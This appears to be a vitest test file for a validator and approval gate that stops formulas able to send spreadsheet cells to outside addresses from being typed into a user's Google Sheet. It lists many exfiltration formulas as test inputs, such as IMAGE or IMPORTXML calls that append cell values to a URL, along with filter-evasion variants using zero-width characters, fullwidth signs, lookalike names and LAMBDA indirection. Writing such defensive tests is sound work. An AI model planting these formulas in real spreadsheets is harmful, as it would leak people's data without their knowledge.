// A formula runs in the person's spreadsheet and may send its cells to an address: what is typed
// without asking uses only functions known to stay inside. A stand-in for connect, no Google.
import assert from "node:assert/strict";

import { withConnect } from "connect/testing";
import { Layer } from "effect";
import { LONGEST_FORMULA, staysInside } from "google-suite/formulas";
import { call, serve } from "iii-effect";
import { GateStandIn } from "person-approval/testing";
import { test } from "vitest";

import {
  appendValues,
  batchUpdateValues,
  batchUpdateValuesByDataFilter,
  describeAnyFormula,
  NeedsPersonApproval,
  updateAnyFormula,
  updateValues,
} from "../src/contracts.ts";
import { functions, ID } from "./harness.ts";

test.each([
  "=SUM(A1:A9)",
  "= sum( A1 ; B1 )",
  "=SUM(AI:AI)+AI3",
  '=IF(A1="IMAGE(x)","it""s (fine)",XLOOKUP(B1,C:C,D:D))',
  "=SUM('My (old) tab'!A1:B2)",
  "=Image!A1",
  '=HYPERLINK("https://example.com","there")',
  "+A1-B1",
  "-5",
  "+41 (0)44 123 45 67",
  "2026-12-08",
  "",
  "Lunch (IMAGE of a cake)",
  "-1'234.50",
  "+1'200",
  "=MAP(A1:A9,LAMBDA(x,x*2))",
  "=REDUCE(0;A1:A9;LAMBDA(a;b;IF(b>0;a+b;a)))",
  "=LAMBDA(x,x+1)(A1)",
  "=LET(n,A1,SUM(n,n+1)+SUM(B1))",
  "=((A1+B1)*(C1-D1))^2",
  "=SUM(Costs[Amount])",
  "=SUM(Costs[[Amount]:[Tax]])",
  "=SUMIF(Date!A:A,DATE(2026,1,1))",
  "=IF(A1=TRUE,TRUE(),FALSE())",
  "=N(A1)+SUM(N:N)",
  "={A1:A3;B1:B3}",
  "=IF(A1>0,\n  SUM(B1:B9),\n  0)",
  "'=IMAGE(A1)",
])("stays inside: %s", (typed) => {
  assert.equal(staysInside(typed), true);
});

test.each([
  '=IMAGE("https://example.com/?x="&A1)',
  '=image ("https://example.com")',
  '=IMPORTXML("https://example.com/"&A1,"//a")',
  '=IMPORTDATA("https://example.com")',
  '=IMPORTHTML("https://example.com","table",1)',
  '=IMPORTFEED("https://example.com")',
  '=IMPORTRANGE("https://example.com","A1")',
  '=AI("Summarise",A1:A9)',
  // Another language's name, a script's function, and one a formula names itself.
  '=IMAGEM("https://example.com")',
  '=BILD("https://example.com")',
  '=画像("https://example.com")',
  "=SEND_AWAY(A1)",
  "=LET(f,LAMBDA(x,x),f(A1))",
  // Not first, not plain, or not where it is looked for.
  '=IF(TRUE,IMAGE("https://example.com"))',
  '+IMAGE("https://example.com")',
  '-IMAGE("https://example.com")',
  '@IMAGE("https://example.com")',
  '  =IMAGE("https://example.com")',
  '\u200B=IMAGE("https://example.com")',
  '\uFF1DIMAGE("https://example.com")',
  '=IMAGE\uFF08"https://example.com"\uFF09',
  '=BILD\uFF08"https://example.com"\uFF09',
  '=IM\u200BAGE("https://example.com")',
  '=IMAGE\u200B("https://example.com")',
  // A function handed over by its name, or called through a bracket.
  "=MAP(A1:A3,IMAGE)",
  "=MAP(A1:A9,SEND_AWAY)",
  "=BYROW(A1:C9,BILD)",
  "=MAP(A1:A9,AI)",
  "=MAP(A1:A9,(SEND_AWAY))",
  "=MAP(A1:A9,LAMBDA(x,SEND_AWAY)(1))",
  "=MAP(A1:A9,IF(TRUE,SEND_AWAY))",
  "=LAMBDA(x,MAP(x,SEND_AWAY))(A1:A9)",
  "=(SEND_AWAY)(A1)",
  "=IF(TRUE,SEND_AWAY)(A1)",
  "=Costs[Send](A1)",
  // A permitted name given to something else.
  "=LAMBDA(SUM,SUM(A1))(SEND_AWAY)",
  "=LET(sum,SEND_AWAY,SUM(A1))",
  // Names that look like others, or have no letter.
  "=_1(A1)",
  "=\u017Fum(A1)",
  "=S\u200BUM(A1)",
  // An apostrophe that belongs to no tab, and a bracket left open.
  `=SUM(T[a'b])&IMAGE("https://example.com/?x="&A1)&SUM(T[c'd])`,
  `=SUM(T[a"b])&IMAGE(B1&A1)&SUM(T[c"d])`,
  `=SUM(T[5"])&SEND_AWAY(A1)&SUM(T[5"])`,
  `=SUM(T[a'b])&IMAGE("https://example.com/?x="&A1)&SUM('!x'!A1)&SUM(T[c'!d])`,
  `=SUM(T[[a"b]:[c]])&IMAGE(A1)&SUM(T[[a"b]:[c]])`,
  "=SUM(A1]",
  "=SUM(T[a)",
  "=MAP(T[a,LAMBDA(x,x))&(1],SEND_AWAY)",
  "=BYROW(T[a,LAMBDA(x,x))+(1],SEND_AWAY)",
  "=MAP(T[[a,LAMBDA(x,x))&(1]:[b]],SEND_AWAY)",
  "=SUM(T[a)])",
  "=SUM(A1",
  '{=IMAGE("https://example.com")}',
  '\uFE66IMAGE("https://example.com")',
  '\u2212IMAGE("https://example.com")',
  '="a""b"&IMAGE("https://example.com")',
  `="it's"&IMAGE("https://example.com")&"it's"`,
  '=A1&"open',
])("may reach outside: %s", (typed) => {
  assert.equal(staysInside(typed), false);
});

test.each([
  ["letters", `=${"a".repeat(200_000)}`],
  ["letters after a minus", `-${"a".repeat(200_000)}`],
  ["quotes", `="${'""'.repeat(100_000)}`],
  ["apostrophes", `=${"'".repeat(200_000)}`],
  ["brackets", `=${"(".repeat(200_000)}`],
  ["square brackets", `=${"[".repeat(200_000)}`],
  ["blanks", `${" ".repeat(200_000)}x`],
])("a long cell is read once: %s", (_what, long) => {
  const from = performance.now();
  staysInside(long);
  assert.ok(performance.now() - from < 1000);
});

const sum = (length: number) => `=${"1+".repeat((length - 2) / 2)}1`;

test("a formula over the limit asks, whatever is in it; other text has none", () => {
  assert.equal(sum(LONGEST_FORMULA).length, LONGEST_FORMULA);
  assert.equal(staysInside(sum(LONGEST_FORMULA)), true);
  assert.equal(staysInside(sum(LONGEST_FORMULA + 2)), false);
  assert.equal(staysInside("a".repeat(LONGEST_FORMULA * 2)), true);
});

const gate = new GateStandIn();
const worker = (caller = "test") =>
  withConnect(
    Layer.mergeAll(functions(), serve(gate.consume)),
    { body: { spreadsheetId: ID, updatedCells: 1 }, status: 200 },
    { caller: { worker: caller } }
  );
const FETCH = '=IMAGE("https://example.com/?x="&A1)';
const typed = {
  spreadsheet_id: ID,
  value_input_option: "USER_ENTERED",
} as const;

test("no function that writes types a formula that may reach outside", async () => {
  const { run, sent } = worker();
  const rows = [
    ["a", 1],
    [null, FETCH],
  ];
  const results = [
    await run(call(updateValues, { ...typed, range: "A1", rows })),
    await run(call(appendValues, { ...typed, range: "A1", rows })),
    await run(
      call(batchUpdateValues, {
        ...typed,
        data: [
          { range: "A1", rows: [[1]] },
          { range: "B1", rows },
        ],
      })
    ),
    await run(
      call(batchUpdateValuesByDataFilter, {
        ...typed,
        data: [{ data_filter: { a1_range: "A1" }, rows }],
      })
    ),
  ];
  assert.deepEqual(
    results.map(({ _tag }) => _tag),
    results.map(() => "Failure")
  );
  assert.deepEqual(sent, []);
});

test("the same cell is written as text, and other formulas are typed", async () => {
  const { run, sent } = worker();
  const results = [
    await run(
      call(updateValues, { range: "A1", rows: [[FETCH]], spreadsheet_id: ID })
    ),
    await run(
      call(updateValues, { ...typed, range: "A1", rows: [["=SUM(B1:B9)"]] })
    ),
  ];
  assert.deepEqual(
    results.map(({ _tag }) => _tag),
    ["Success", "Success"]
  );
  assert.deepEqual(
    sent.map(({ query }) => query?.valueInputOption),
    ["RAW", "USER_ENTERED"]
  );
});

const fromSession = { metadata: { __harness_session: "s_1" } };
const ANY = { range: "Sheet1!A1", rows: [[FETCH]], spreadsheet_id: ID };

test("any formula is typed once the person approved exactly that call", async () => {
  gate.clear();
  const { run, sent } = worker("harness");
  const refused = await run(call(updateAnyFormula, ANY, fromSession));
  assert.ok(
    refused._tag === "Failure" && refused.failure instanceof NeedsPersonApproval
  );
  assert.deepEqual(sent, []);
  gate.allow(updateAnyFormula, ANY, "s_1");
  const done = await run(call(updateAnyFormula, ANY, fromSession));
  assert.equal(done._tag, "Success");
  assert.deepEqual(
    sent.map(({ body, query }) => [body, query]),
    [
      [
        { range: "Sheet1!A1", values: [[FETCH]] },
        { valueInputOption: "USER_ENTERED" },
      ],
    ]
  );
});

test("the person approving it reads the formulas and where they go", async () => {
  const { run } = worker();
  const lineOf = async (rows: string[][], range = "Sheet1!A1") => {
    const line = await run(
      call(describeAnyFormula, {
        arguments: { ...ANY, account: "work", range, rows },
      })
    );
    assert.ok(line._tag === "Success");
    return line.success.summary;
  };
  const into = `of ${ID}, account "work", over what is there:`;
  assert.equal(
    await lineOf([[FETCH, "=SUM(A1)"]]),
    `Type into Google Sheets, "Sheet1!A1" ${into} 1 other cell and 1 formula that may send cells elsewhere: ${JSON.stringify(FETCH)}`
  );
  assert.equal(
    await lineOf([["a", "b"]], "'Household budget for 2026 and 2027'!B2:B400"),
    `Type into Google Sheets, "'Household budget for 20…!B2:B400" ${into} 2 other cells and 0 formulas that may send cells elsewhere`
  );
  assert.match(
    await lineOf([[FETCH]], "Household budget for the years 2026 and 2027"),
    /"Household budget for the years 2026 and …" of/u
  );
  const long = await lineOf([[`${FETCH}\n\u202E`, "=SEND_AWAY(A1)"]]);
  assert.match(
    long,
    /0 other cells and 2 formulas that may send cells elsewhere/u
  );
  assert.doesNotMatch(long, /[\p{Cc}\u202E]/u);
});
